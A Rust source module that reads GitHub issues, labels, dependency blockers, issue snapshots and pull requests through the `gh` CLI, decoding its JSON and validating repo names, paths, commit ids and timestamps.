//! Reads from GitHub: issues, comments, labels and pull requests.
//!
//! Each read runs `gh` through [`Gh::gh`] and reads its answer, so the real `gh` and the
//! fake are read alike. Ported from the reading half of the runner's `src/tracker/github.ts`,
//! and from `src/tracker/approvalHistory.ts`, the pure half of the approval rule.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::time::Duration;

use serde::de::DeserializeOwned;

use super::gh::{invalid_argument, parse_error};
use super::write::{github_refusal, queue_branch};
use super::{Gh, OtherKind, TrackerError};
use crate::factory::decision;
use crate::factory::lifecycle::approval::{Approval, Refusal, TextCheck};
use crate::factory::lifecycle::{State, depends_on};
use crate::factory::text::{digits, escape_line_ends, is_commit_id};

// ---------------------------------------------------------------------------------------------
// Shared: running a read and decoding its answer.
// ---------------------------------------------------------------------------------------------

/// Runs a read and decodes its stdout as JSON of the shape `T`; serde's complaint joins
/// `expected`.
pub(crate) fn gh_json<T, G>(gh: &G, args: &[String], expected: &str) -> Result<T, TrackerError>
where
    T: DeserializeOwned,
    G: Gh + ?Sized,
{
    let stdout = gh.gh(args)?;
    decode(args, expected, &stdout)
}

/// Decodes `text` as JSON of the shape `T`, or the parse error for the call with `args`.
pub(crate) fn decode<T: DeserializeOwned>(
    args: &[String],
    expected: &str,
    text: &str,
) -> Result<T, TrackerError> {
    serde_json::from_str(text).map_err(|error| decode_error(args, expected, &error))
}

/// The parse error for the call with `args`, with serde's complaint on one line.
fn decode_error(args: &[String], expected: &str, error: &serde_json::Error) -> TrackerError {
    let why = error
        .to_string()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    parse_error(args, &format!("{expected} ({why})"))
}

/// Runs `gh api --paginate` and collects the rows of every JSON array in stdout: gh prints
/// either one merged array or one array per page.
pub(crate) fn gh_pages<T, G>(
    gh: &G,
    args: &[String],
    expected: &str,
) -> Result<Vec<T>, TrackerError>
where
    T: DeserializeOwned,
    G: Gh + ?Sized,
{
    let stdout = gh.gh(args)?;
    let mut rows = Vec::new();
    let mut pages = 0;
    for page in serde_json::Deserializer::from_str(&stdout).into_iter::<Vec<T>>() {
        rows.extend(page.map_err(|error| decode_error(args, expected, &error))?);
        pages += 1;
    }
    if pages == 0 {
        return Err(parse_error(args, &format!("{expected} (output was empty)")));
    }
    Ok(rows)
}

/// The arguments of a GraphQL `query` about issue or pull request `number` of `repo`, or the
/// parse error for a repo not written as `owner/name`.
pub(crate) fn issue_query_args(
    repo: &str,
    query: &str,
    number: u64,
) -> Result<Vec<String>, TrackerError> {
    let Some((owner, name)) = repo.split_once('/') else {
        return Err(parse_error(
            &["api".into(), "graphql".into()],
            &format!("a repo written as owner/name, got `{repo}`"),
        ));
    };
    Ok(vec![
        "api".into(),
        "graphql".into(),
        "-f".into(),
        format!("query={query}"),
        "-f".into(),
        format!("owner={owner}"),
        "-f".into(),
        format!("name={name}"),
        "-F".into(),
        format!("number={number}"),
    ])
}

/// `text` quoted for an error message, on one line.
pub(crate) fn quoted(text: &str) -> String {
    format!("\"{}\"", escape_line_ends(text))
}

/// Whether `text` is GitHub's uniform UTC form `YYYY-MM-DDTHH:MM:SSZ`, so ordering the text
/// orders the times.
pub fn is_utc_second(text: &str) -> bool {
    let b = text.as_bytes();
    let digits = |range: std::ops::Range<usize>| b[range].iter().all(u8::is_ascii_digit);
    b.len() == 20
        && digits(0..4)
        && b[4] == b'-'
        && digits(5..7)
        && b[7] == b'-'
        && digits(8..10)
        && b[10] == b'T'
        && digits(11..13)
        && b[13] == b':'
        && digits(14..16)
        && b[16] == b':'
        && digits(17..19)
        && b[19] == b'Z'
}

/// Whether an account's login is an instructor's, in ASCII case. A deleted account (none)
/// never is.
pub fn is_instructor(login: Option<&str>, instructors: &[String]) -> bool {
    login.is_some_and(|login| crate::secrets::lists_login(instructors, login))
}

// Listings, one issue, blockers, pull requests, checks, branches and files.

/// How many issues one listing of a label reads; past this the oldest are left out.
pub const LIST_LIMIT: usize = 200;

/// The most a file read through the contents API may be. A project config is a few lines.
pub const MAX_FILE_BYTES: u64 = 64 * 1024;

/// The most issues a `## Depends on` section may name. Each costs a `gh` call on every check,
/// so a longer list is refused rather than read.
pub const MAX_DEPENDS_ON: usize = 100;

/// An open issue in a listing.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct IssueSummary {
    pub number: u64,
    pub title: String,
    pub assignees: Vec<String>,
    /// The label names.
    pub labels: Vec<String>,
}

/// `cut` is set when the listing had more than [`LIST_LIMIT`] items.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Listing<T> {
    pub items: Vec<T>,
    pub cut: bool,
}

/// One issue as `gh issue view` reads it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct IssueDetail {
    pub number: u64,
    pub title: String,
    /// Empty for an issue with no description.
    pub body: String,
    pub labels: Vec<String>,
    pub assignees: Vec<String>,
    /// The author's login; `None` when GitHub gives none (a deleted account).
    pub author: Option<String>,
    /// The state of the one `factory:*` label; `None` for none, several or an unknown one.
    pub state: Option<State>,
    /// GitHub has the issue closed.
    pub closed: bool,
}

/// One issue as [`issue_labels`] reads it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct IssueLabels {
    pub number: u64,
    /// The label names.
    pub labels: Vec<String>,
    /// GitHub has the issue closed.
    pub closed: bool,
}

/// An open issue that blocks another one.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Blocker {
    /// `owner/name` of the repo the blocking issue is in.
    pub repo: String,
    pub number: u64,
    pub readable: bool,
}

/// Whether GitHub can merge a pull request into its base. GitHub computes it lazily: the read
/// that answers `Unknown` starts the computation, and a later read usually has the answer.
#[derive(Clone, Copy, Debug, PartialEq, Eq, serde::Serialize)]
#[cfg_attr(test, derive(ts_rs::TS))]
#[serde(rename_all = "snake_case")]
pub enum Mergeable {
    Mergeable,
    Conflicting,
    Unknown,
}

impl Mergeable {
    fn named(name: &str) -> Self {
        match name {
            "MERGEABLE" => Self::Mergeable,
            "CONFLICTING" => Self::Conflicting,
            _ => Self::Unknown,
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum MergeState {
    Behind,
    Blocked,
    Clean,
    Dirty,
    Draft,
    HasHooks,
    Unstable,
    Unknown,
}

impl MergeState {
    fn named(name: Option<&str>) -> Self {
        match name {
            Some("BEHIND") => Self::Behind,
            Some("BLOCKED") => Self::Blocked,
            Some("CLEAN") => Self::Clean,
            Some("DIRTY") => Self::Dirty,
            Some("DRAFT") => Self::Draft,
            Some("HAS_HOOKS") => Self::HasHooks,
            Some("UNSTABLE") => Self::Unstable,
            _ => Self::Unknown,
        }
    }
}

/// One pull request, as `gh pr view` reads it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PullRequest {
    pub number: u64,
    pub is_draft: bool,
    /// Neither merged nor closed.
    pub open: bool,
    /// Merged into its base.
    pub merged: bool,
    /// The branch the pull request comes from.
    pub head_ref: String,
    /// The head is in a fork, not in this repo.
    pub cross_repository: bool,
    /// The branch the pull request merges into.
    pub base_ref: String,
    /// The commit the head branch points at, as GitHub reports it.
    pub head_sha: String,
    pub mergeable: Mergeable,
    pub merge_state: MergeState,
    /// When it was opened, as GitHub writes it: `YYYY-MM-DDTHH:MM:SSZ`.
    pub created_at: String,
}

/// An open pull request as a listing gives it. Forks and other bases are listed too: the
/// caller decides which is the factory's own.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct OpenPullRequest {
    pub number: u64,
    pub url: String,
    pub head_ref: String,
    pub base_ref: String,
    pub cross_repository: bool,
    /// The login that opened it; `None` when GitHub names none.
    pub author: Option<String>,
}

/// How one required check stands on a commit: `Passed` when every run completed as `success`
/// or `neutral`, `Failed` when one completed as anything else, `Pending` when a run has not
/// completed, and `Missing` when no run of that name has a result or a run was skipped and
/// none failed or is pending. That is how [`checks`] reads a run; [`actions_checks`] passes a
/// run on `success` alone, so a `neutral` run is `Failed` there.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CheckState {
    Passed,
    Failed,
    Pending,
    Missing,
}

/// One required check as read for a commit.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct CheckStatus {
    /// The name that was asked for.
    pub name: String,
    pub state: CheckState,
    /// What GitHub says about the run that decided `state`: its conclusion when it completed,
    /// its status when it did not, and empty for a check with no run at all.
    pub conclusion: String,
    /// The run's page on GitHub, when it has one.
    pub url: Option<String>,
}

/// The fields `open_pull_requests_on_head` asks `gh pr list` for.
const PR_LIST_FIELDS: &str = "number,url,headRefName,baseRefName,isCrossRepository,author";

#[derive(serde::Deserialize)]
struct RawLogin {
    login: String,
}

#[derive(serde::Deserialize)]
struct RawLabel {
    name: String,
}

#[derive(serde::Deserialize)]
struct RawIssueSummary {
    number: u64,
    title: String,
    assignees: Vec<RawLogin>,
    labels: Vec<RawLabel>,
}

#[derive(serde::Deserialize, PartialEq, Eq)]
#[serde(rename_all = "UPPERCASE")]
enum IssueState {
    Open,
    Closed,
}

#[derive(serde::Deserialize)]
struct RawNamedAnswer {
    data: RawNamedData,
}

#[derive(serde::Deserialize)]
struct RawNamedData {
    repository: RawNamed,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawNamed {
    name_with_owner: String,
}

/// The answer to [`issue_labels`]'s query: each alias with the issue it found, or null.
#[derive(serde::Deserialize)]
struct RawLabelledAnswer {
    data: HashMap<String, Option<RawLabelled>>,
}

/// An issue the batched read found. GitHub answers an empty object for a number it has as
/// something other than an issue, so every field may be missing.
#[derive(serde::Deserialize)]
struct RawLabelled {
    #[serde(default)]
    number: Option<u64>,
    #[serde(default)]
    state: Option<IssueState>,
    #[serde(default)]
    labels: Option<RawLabelNodes>,
}

#[derive(serde::Deserialize)]
struct RawLabelNodes {
    nodes: Vec<RawLabel>,
}

#[derive(serde::Deserialize)]
struct RawIssueView {
    number: u64,
    title: String,
    #[serde(default)]
    body: Option<String>,
    labels: Vec<RawLabel>,
    assignees: Vec<RawLogin>,
    state: IssueState,
    #[serde(default)]
    author: Option<RawLogin>,
}

#[derive(serde::Deserialize)]
struct RawBlocker {
    number: u64,
    state: String,
    #[serde(default)]
    repository_url: Option<String>,
}

#[derive(serde::Deserialize)]
struct RawRestState {
    state: String,
}

#[derive(serde::Deserialize)]
struct RawRepoView {
    #[serde(default)]
    default_branch: Option<String>,
}

#[derive(serde::Deserialize)]
struct RawRefObject {
    sha: String,
    #[serde(rename = "type")]
    kind: String,
}

#[derive(serde::Deserialize)]
struct RawRefView {
    object: RawRefObject,
}

#[derive(serde::Deserialize)]
struct RawPullRequest {
    number: u64,
    #[serde(rename = "isDraft")]
    is_draft: bool,
    state: String,
    #[serde(rename = "headRefName")]
    head_ref_name: String,
    #[serde(rename = "isCrossRepository")]
    is_cross_repository: bool,
    #[serde(rename = "baseRefName")]
    base_ref_name: String,
    #[serde(rename = "headRefOid")]
    head_ref_oid: String,
    mergeable: String,
    #[serde(rename = "mergeStateStatus", default)]
    merge_state_status: serde_json::Value,
    #[serde(rename = "createdAt")]
    created_at: String,
}

#[derive(serde::Deserialize)]
struct RawListedAuthor {
    login: String,
    /// `__typename` comes from GraphQL alone: `gh pr list` already writes a bot as `app/<slug>`.
    #[serde(rename = "__typename", default)]
    typename: Option<String>,
}

#[derive(serde::Deserialize)]
struct RawListedPullRequest {
    number: u64,
    url: String,
    #[serde(rename = "headRefName")]
    head_ref_name: String,
    #[serde(rename = "baseRefName")]
    base_ref_name: String,
    #[serde(rename = "isCrossRepository")]
    is_cross_repository: bool,
    #[serde(default)]
    author: Option<RawListedAuthor>,
}

#[derive(serde::Deserialize)]
struct RawCheckRun {
    name: String,
    status: String,
    #[serde(default)]
    conclusion: Option<String>,
    #[serde(default)]
    html_url: Option<String>,
}

#[derive(serde::Deserialize)]
struct RawFileView {
    #[serde(rename = "type")]
    kind: String,
    #[serde(default)]
    encoding: Option<String>,
    size: u64,
    #[serde(default)]
    content: Option<String>,
}

/// Failed beats pending beats missing beats passed: a check passes only when every run passed.
fn check_rank(state: CheckState) -> u8 {
    match state {
        CheckState::Failed => 3,
        CheckState::Pending => 2,
        CheckState::Missing => 1,
        CheckState::Passed => 0,
    }
}

/// The state one check run decides, and the word GitHub gave for it.
fn check_outcome(status: &str, conclusion: Option<&str>) -> (CheckState, String) {
    if status != "completed" {
        return (CheckState::Pending, status.to_string());
    }
    match conclusion {
        Some(word @ ("success" | "neutral")) => (CheckState::Passed, word.to_string()),
        // Nothing ran. The factory's pull request is a draft until the checks pass, and a job
        // guarded by "not a draft" is skipped on it.
        Some("skipped") => (CheckState::Missing, "skipped".to_string()),
        other => (CheckState::Failed, other.unwrap_or("completed").to_string()),
    }
}

/// A branch name as a path under `refs/heads/` in the API; `None` for a name that could leave
/// it.
fn encode_branch(branch: &str) -> Option<String> {
    if !is_branch_path(branch) {
        return None;
    }
    let parts: Vec<String> = branch.split('/').map(encode_segment).collect();
    Some(parts.join("/"))
}

pub(super) fn encode_segment(text: &str) -> String {
    let mut out = String::new();
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'.' | b'_' | b'~') {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

pub(super) fn is_plain_file_path(path: &str) -> bool {
    path.split('/').all(is_plain_segment)
}

fn is_plain_segment(part: &str) -> bool {
    part != "."
        && part != ".."
        && !part.is_empty()
        && part
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
}

/// The open issues with `state`'s label.
pub fn list_issues<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    state: State,
) -> Result<Listing<IssueSummary>, TrackerError> {
    let args = vec![
        "issue".to_string(),
        "list".into(),
        "--repo".into(),
        repo.into(),
        "--state".into(),
        "open".into(),
        "--label".into(),
        state.label().into(),
        "--limit".into(),
        (LIST_LIMIT + 1).to_string(),
        "--json".into(),
        "number,title,assignees,labels".into(),
    ];
    let raw: Vec<RawIssueSummary> = gh_json(gh, &args, "a JSON array of issues")?;
    let cut = raw.len() > LIST_LIMIT;
    let items = raw
        .into_iter()
        .take(LIST_LIMIT)
        .map(|item| IssueSummary {
            number: item.number,
            title: item.title,
            assignees: item.assignees.into_iter().map(|a| a.login).collect(),
            labels: item.labels.into_iter().map(|l| l.name).collect(),
        })
        .collect();
    Ok(Listing { items, cut })
}

/// The labels the snapshot's search asks for, every `factory:*` label, in the order its query
/// names them.
pub const SNAPSHOT_STATES: [State; 7] = [
    State::Ready,
    State::Triage,
    State::NeedsInfo,
    State::Building,
    State::PrOpen,
    State::Stuck,
    State::Proposed,
];

pub fn snapshot_labels() -> String {
    SNAPSHOT_STATES.map(State::label).join(",")
}

/// The most pages one snapshot reads. With more left, every state of it is cut.
pub const SNAPSHOT_PAGES: usize = 10;

/// The snapshot's search: a page of 100 open issues of the query `$q`, after the cursor
/// `$after`, each with what the pass and its reads use, and the quota the page spent.
const SNAPSHOT_QUERY: &str = "query($q: String!, $after: String) { \
search(type: ISSUE, first: 100, after: $after, query: $q) { \
pageInfo { hasNextPage endCursor } \
nodes { ... on Issue { number title body updatedAt author { login } assignees(first: 10) { nodes { login } } labels(first: 30) { nodes { name } } } } } \
rateLimit { cost remaining limit resetAt } }";

/// One open issue as the snapshot read it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SnapshotIssue {
    pub number: u64,
    pub title: String,
    /// Empty for an issue with no description.
    pub body: String,
    /// When GitHub last changed the issue, as GitHub wrote it.
    pub updated_at: String,
    /// The author's login; `None` when GitHub gives none (a deleted account).
    pub author: Option<String>,
    pub assignees: Vec<String>,
    /// The label names.
    pub labels: Vec<String>,
}

/// A project's open issues that carry any `factory:*` label, as one search read them.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct IssueSnapshot {
    /// The clock reading taken as the read began.
    pub read_at: Duration,
    /// The tracker's count of the repo's label writes as the read began: a write since moves it.
    pub label_writes: u64,
    /// Each issue once, in the order the search answered them.
    pub issues: Vec<SnapshotIssue>,
    /// The search had more than [`SNAPSHOT_PAGES`] pages: every state's listing is cut.
    pub cut: bool,
}

impl IssueSnapshot {
    /// The open issues with `state`'s label, at most [`LIST_LIMIT`], as [`list_issues`] answers
    /// them. An issue with two `factory:*` labels is in both states' listings.
    pub fn listing(&self, state: State) -> Listing<IssueSummary> {
        let label = state.label();
        let mut with: Vec<&SnapshotIssue> = self
            .issues
            .iter()
            .filter(|issue| issue.labels.iter().any(|name| name == label))
            .collect();
        let cut = self.cut || with.len() > LIST_LIMIT;
        with.truncate(LIST_LIMIT);
        let items = with
            .into_iter()
            .map(|issue| IssueSummary {
                number: issue.number,
                title: issue.title.clone(),
                assignees: issue.assignees.clone(),
                labels: issue.labels.clone(),
            })
            .collect();
        Listing { items, cut }
    }

    /// The issue numbered `number`, if the snapshot holds it.
    pub fn issue(&self, number: u64) -> Option<&SnapshotIssue> {
        self.issues.iter().find(|issue| issue.number == number)
    }

    /// How long before `now` the snapshot was read, on the clock it was read on.
    pub fn age(&self, now: Duration) -> Duration {
        now.saturating_sub(self.read_at)
    }
}

#[derive(serde::Deserialize)]
struct RawSearchAnswer {
    data: RawSearchData,
}

#[derive(serde::Deserialize)]
struct RawSearchData {
    search: RawSearch,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawSearch {
    page_info: RawSearchPageInfo,
    nodes: Vec<RawSearchNode>,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawSearchPageInfo {
    has_next_page: bool,
    end_cursor: Option<String>,
}

/// A search result: an issue, or `{}` for anything the `... on Issue` fragment does not cover.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
struct RawSearchNode {
    number: Option<u64>,
    #[serde(default)]
    title: String,
    #[serde(default)]
    body: Option<String>,
    #[serde(default)]
    updated_at: String,
    #[serde(default)]
    author: Option<RawLogin>,
    #[serde(default)]
    assignees: Option<RawNodes<RawLogin>>,
    #[serde(default)]
    labels: Option<RawNodes<RawLabel>>,
}

#[derive(serde::Deserialize)]
struct RawNodes<T> {
    nodes: Vec<T>,
}

/// The project's open issues with any `factory:*` label: one GraphQL search, read a page of
/// 100 at a time until GitHub says there are no more, at most [`SNAPSHOT_PAGES`] pages.
/// `read_at` is the caller's clock reading as the read begins, and the snapshot keeps the
/// tracker's count of the repo's label writes from before the first page.
pub fn snapshot<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    read_at: Duration,
) -> Result<IssueSnapshot, TrackerError> {
    // The repo goes into the search's query text: anything but a plain `owner/name` could
    // widen or change the search, so it is refused before any call.
    let plain = repo
        .split_once('/')
        .is_some_and(|(owner, name)| is_plain_segment(owner) && is_plain_segment(name));
    if !plain {
        return Err(invalid_argument(repo, "a repo written as owner/name"));
    }
    let label_writes = gh.label_writes(repo);
    let q = format!("repo:{repo} is:issue is:open label:{}", snapshot_labels());
    let mut issues: Vec<SnapshotIssue> = Vec::new();
    let mut seen: HashSet<u64> = HashSet::new();
    let mut after: Option<String> = None;
    let mut cut = false;
    for page in 0..SNAPSHOT_PAGES {
        let mut args = vec![
            "api".to_string(),
            "graphql".into(),
            "-f".into(),
            format!("query={SNAPSHOT_QUERY}"),
            "-f".into(),
            format!("q={q}"),
        ];
        if let Some(cursor) = &after {
            args.push("-f".into());
            args.push(format!("after={cursor}"));
        }
        let answer: RawSearchAnswer =
            gh_json(gh, &args, "a GraphQL response with a page of the search")?;
        let search = answer.data.search;
        for node in search.nodes {
            // Not an issue, or one an earlier page already gave: GitHub's pages can overlap
            // when an issue changes between them.
            let Some(number) = node.number else {
                continue;
            };
            if !seen.insert(number) {
                continue;
            }
            issues.push(SnapshotIssue {
                number,
                title: node.title,
                body: node.body.unwrap_or_default(),
                updated_at: node.updated_at,
                author: node.author.map(|a| a.login),
                assignees: node
                    .assignees
                    .map(|a| a.nodes.into_iter().map(|a| a.login).collect())
                    .unwrap_or_default(),
                labels: node
                    .labels
                    .map(|l| l.nodes.into_iter().map(|l| l.name).collect())
                    .unwrap_or_default(),
            });
        }
        if !search.page_info.has_next_page {
            break;
        }
        let Some(cursor) = search.page_info.end_cursor else {
            return Err(parse_error(
                &args,
                "a cursor for the next page of the search, since GitHub says there is one",
            ));
        };
        if page + 1 == SNAPSHOT_PAGES {
            cut = true;
        }
        after = Some(cursor);
    }
    Ok(IssueSnapshot {
        read_at,
        label_writes,
        issues,
        cut,
    })
}

/// The factory state an issue's labels give: the state of its one `factory:*` label; `None`
/// when it has none, several, or one no state is named by.
pub fn factory_state(labels: &[String]) -> Option<State> {
    let factory: Vec<&String> = labels
        .iter()
        .filter(|name| name.starts_with(State::PREFIX))
        .collect();
    match factory.as_slice() {
        [one] => State::from_label(one),
        _ => None,
    }
}

/// One issue with its labels, assignees, body, author and state.
pub fn issue<G: Gh + ?Sized>(gh: &G, repo: &str, number: u64) -> Result<IssueDetail, TrackerError> {
    let args = vec![
        "issue".to_string(),
        "view".into(),
        number.to_string(),
        "--repo".into(),
        repo.into(),
        "--json".into(),
        "number,title,body,labels,assignees,state,author".into(),
    ];
    let raw: RawIssueView = gh_json(gh, &args, "an object describing an issue")?;
    let labels: Vec<String> = raw.labels.into_iter().map(|l| l.name).collect();
    let state = factory_state(&labels);
    Ok(IssueDetail {
        number: raw.number,
        title: raw.title,
        body: raw.body.unwrap_or_default(),
        assignees: raw.assignees.into_iter().map(|a| a.login).collect(),
        author: raw.author.map(|a| a.login),
        state,
        closed: raw.state == IssueState::Closed,
        labels,
    })
}

/// The fragment [`issue_labels`] reads each issue by. GitHub puts at most 100 labels on an
/// issue, so one page holds them all.
const LABELLED_FRAGMENT: &str =
    "fragment Labelled on Issue { number state labels(first: 100) { nodes { name } } }";

/// How many issues one [`issue_labels`] call reads, so a query stays well inside the argument
/// size and GitHub's limits however many numbers are asked for.
const LABELLED_PER_CALL: usize = 100;

const NAME_WITH_OWNER_QUERY: &str = "query($owner: String!, $name: String!) { repository(owner: $owner, name: $name) { nameWithOwner } }";

/// The labels and open or closed state of each issue numbered, read 100 to a GraphQL call;
/// any failed call fails the read. A number GitHub has no issue for is not in the answer: each
/// is looked up by its URL, which GitHub answers with null, where `issue(number:)` would fail
/// the whole call.
pub fn issue_labels<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    numbers: &[u64],
) -> Result<BTreeMap<u64, IssueLabels>, TrackerError> {
    let numbers: Vec<u64> = numbers
        .iter()
        .copied()
        .collect::<BTreeSet<u64>>()
        .into_iter()
        .collect();
    if numbers.is_empty() {
        return Ok(BTreeMap::new());
    }
    // Each URL names the repo, so one not written as a plain `owner/name` would send every
    // lookup elsewhere and let every run go: refuse it before any call.
    let Some((owner, name)) = plain_owner_and_name(repo) else {
        return Err(invalid_argument(repo, "a repo written as owner/name"));
    };
    let spelled = name_with_owner(gh, owner, name)?;
    let mut found = BTreeMap::new();
    for chunk in numbers.chunks(LABELLED_PER_CALL) {
        found.extend(issue_labels_of(gh, &spelled, chunk)?);
    }
    Ok(found)
}

pub(super) fn plain_owner_and_name(repo: &str) -> Option<(&str, &str)> {
    repo.split_once('/')
        .filter(|(owner, name)| is_plain_segment(owner) && is_plain_segment(name))
}

fn name_with_owner<G: Gh + ?Sized>(
    gh: &G,
    owner: &str,
    name: &str,
) -> Result<String, TrackerError> {
    let args = [
        "api".to_string(),
        "graphql".into(),
        "-f".into(),
        format!("query={NAME_WITH_OWNER_QUERY}"),
        "-f".into(),
        format!("owner={owner}"),
        "-f".into(),
        format!("name={name}"),
    ];
    let expected = "a GraphQL response with the repo's name and owner";
    let answer: RawNamedAnswer = gh_json(gh, &args, expected)?;
    let spelled = answer.data.repository.name_with_owner;
    if plain_owner_and_name(&spelled).is_none() {
        return Err(parse_error(&args, expected));
    }
    Ok(spelled)
}

/// One call of [`issue_labels`]: `numbers`, at most [`LABELLED_PER_CALL`] of them. Each URL is
/// passed as a variable, so the query text holds nothing read from outside.
fn issue_labels_of<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    numbers: &[u64],
) -> Result<BTreeMap<u64, IssueLabels>, TrackerError> {
    let declared: Vec<String> = numbers.iter().map(|n| format!("$u{n}: URI!")).collect();
    let asked: Vec<String> = numbers
        .iter()
        .map(|n| format!("i{n}: resource(url: $u{n}) {{ ...Labelled }}"))
        .collect();
    let mut args = vec![
        "api".to_string(),
        "graphql".into(),
        "-f".into(),
        format!(
            "query=query({}) {{ {} }} {LABELLED_FRAGMENT}",
            declared.join(", "),
            asked.join(" ")
        ),
    ];
    for n in numbers {
        args.push("-f".into());
        args.push(format!("u{n}={}", crate::factory::issue_url(repo, *n)));
    }
    let answer: RawLabelledAnswer =
        gh_json(gh, &args, "a GraphQL response with each issue asked for")?;
    let mut found = BTreeMap::new();
    for &number in numbers {
        let Some(read) = answer.data.get(&format!("i{number}")) else {
            return Err(parse_error(
                &args,
                &format!("a GraphQL response naming issue {number}"),
            ));
        };
        // Null for no such issue, an object without a number for something other than an issue,
        // and another number for an issue the URL led elsewhere: none is the issue asked for.
        let Some(read) = read.as_ref().filter(|read| read.number == Some(number)) else {
            continue;
        };
        let (Some(state), Some(labels)) = (&read.state, &read.labels) else {
            return Err(parse_error(
                &args,
                &format!("issue {number} with its state and labels"),
            ));
        };
        found.insert(
            number,
            IssueLabels {
                number,
                labels: labels.nodes.iter().map(|l| l.name.clone()).collect(),
                closed: *state == IssueState::Closed,
            },
        );
    }
    Ok(found)
}

/// The open issues GitHub's dependency links say block `issue`.
pub fn open_blockers<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
) -> Result<Vec<Blocker>, TrackerError> {
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/issues/{issue}/dependencies/blocked_by"),
        "--paginate".into(),
    ];
    let listed: Vec<RawBlocker> = gh_pages(gh, &args, "JSON arrays of issues")?;
    let mut open = Vec::new();
    for raw in listed.into_iter().filter(|row| row.state != "closed") {
        // The blocker's repo is named in `repository_url`. Without it the caller would have to
        // guess, so the answer is an error and the issue is not claimed.
        let url = raw.repository_url.unwrap_or_default();
        let named = url
            .find("/repos/")
            .map(|cut| &url[cut + "/repos/".len()..])
            .unwrap_or("");
        let parts: Vec<&str> = named.split('/').collect();
        if parts.len() != 2 || parts[0].is_empty() || parts[1].is_empty() {
            return Err(parse_error(
                &args,
                &format!(
                    "issues that each name their repo in repository_url (#{} did not)",
                    raw.number
                ),
            ));
        }
        open.push(Blocker {
            repo: named.to_string(),
            number: raw.number,
            readable: true,
        });
    }
    Ok(open)
}

/// The issues the `## Depends on` section of `body`, the body of `repo`'s issue `issue`, names
/// that are not closed. The body is the caller's; each named issue's state is read by REST.
pub fn text_blockers<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    body: &str,
) -> Result<Vec<Blocker>, TrackerError> {
    let named = depends_on::blockers(body);
    if named.len() > MAX_DEPENDS_ON {
        return Err(TrackerError::Other {
            kind: OtherKind::Parse,
            message: format!(
                "the Depends on section of {repo}#{issue} names {} issues: at most \
                 {MAX_DEPENDS_ON} are read",
                named.len()
            ),
        });
    }
    let mut open = Vec::new();
    for reference in named {
        let named_repo = reference.repo.unwrap_or_else(|| repo.to_string());
        let args = vec![
            "api".to_string(),
            format!("repos/{named_repo}/issues/{}", reference.number),
        ];
        let readable =
            match gh_json::<RawRestState, _>(gh, &args, "an object with the issue's state") {
                Ok(read) if read.state == "closed" => continue,
                Ok(_) => true,
                Err(TrackerError::NotFound { .. }) => false,
                Err(error) => return Err(error),
            };
        open.push(Blocker {
            repo: named_repo,
            number: reference.number,
            readable,
        });
    }
    Ok(open)
}

/// The pull request; `None` for a number the repo does not have.
pub fn pull_request<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    number: u64,
) -> Result<Option<PullRequest>, TrackerError> {
    let args = vec![
        "pr".to_string(),
        "view".into(),
        number.to_string(),
        "--repo".into(),
        repo.into(),
        "--json".into(),
        "number,isDraft,state,headRefName,isCrossRepository,baseRefName,headRefOid,mergeable,mergeStateStatus,createdAt"
            .into(),
    ];
    let stdout = match gh.gh(&args) {
        Ok(stdout) => stdout,
        Err(
            error @ (TrackerError::Other {
                kind: OtherKind::Failed,
                ..
            }
            | TrackerError::NotFound { .. }),
        ) if error
            .to_string()
            .to_lowercase()
            .contains("could not resolve to a pullrequest") =>
        {
            return Ok(None);
        }
        Err(error) => return Err(error),
    };
    let raw: RawPullRequest = decode(&args, "an object describing a pull request", &stdout)?;
    if !is_commit_id(&raw.head_ref_oid) {
        return Err(parse_error(
            &args,
            "a pull request and its full head commit id",
        ));
    }
    if !is_utc_second(&raw.created_at) {
        return Err(parse_error(
            &args,
            "a pull request's creation time as YYYY-MM-DDTHH:MM:SSZ",
        ));
    }
    Ok(Some(PullRequest {
        number: raw.number,
        is_draft: raw.is_draft,
        open: raw.state == "OPEN",
        merged: raw.state == "MERGED",
        head_ref: raw.head_ref_name,
        cross_repository: raw.is_cross_repository,
        base_ref: raw.base_ref_name,
        head_sha: raw.head_ref_oid,
        mergeable: Mergeable::named(&raw.mergeable),
        merge_state: MergeState::named(raw.merge_state_status.as_str()),
        created_at: raw.created_at,
    }))
}

#[derive(serde::Deserialize)]
struct RawPullText {
    title: String,
    #[serde(default)]
    body: Option<String>,
}

pub fn pull_request_text<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    number: u64,
) -> Result<(String, String), TrackerError> {
    let args = vec![
        "pr".to_string(),
        "view".into(),
        number.to_string(),
        "--repo".into(),
        repo.into(),
        "--json".into(),
        "title,body".into(),
    ];
    let raw: RawPullText = gh_json(gh, &args, "an object with a pull request's title and body")?;
    Ok((raw.title, raw.body.unwrap_or_default()))
}

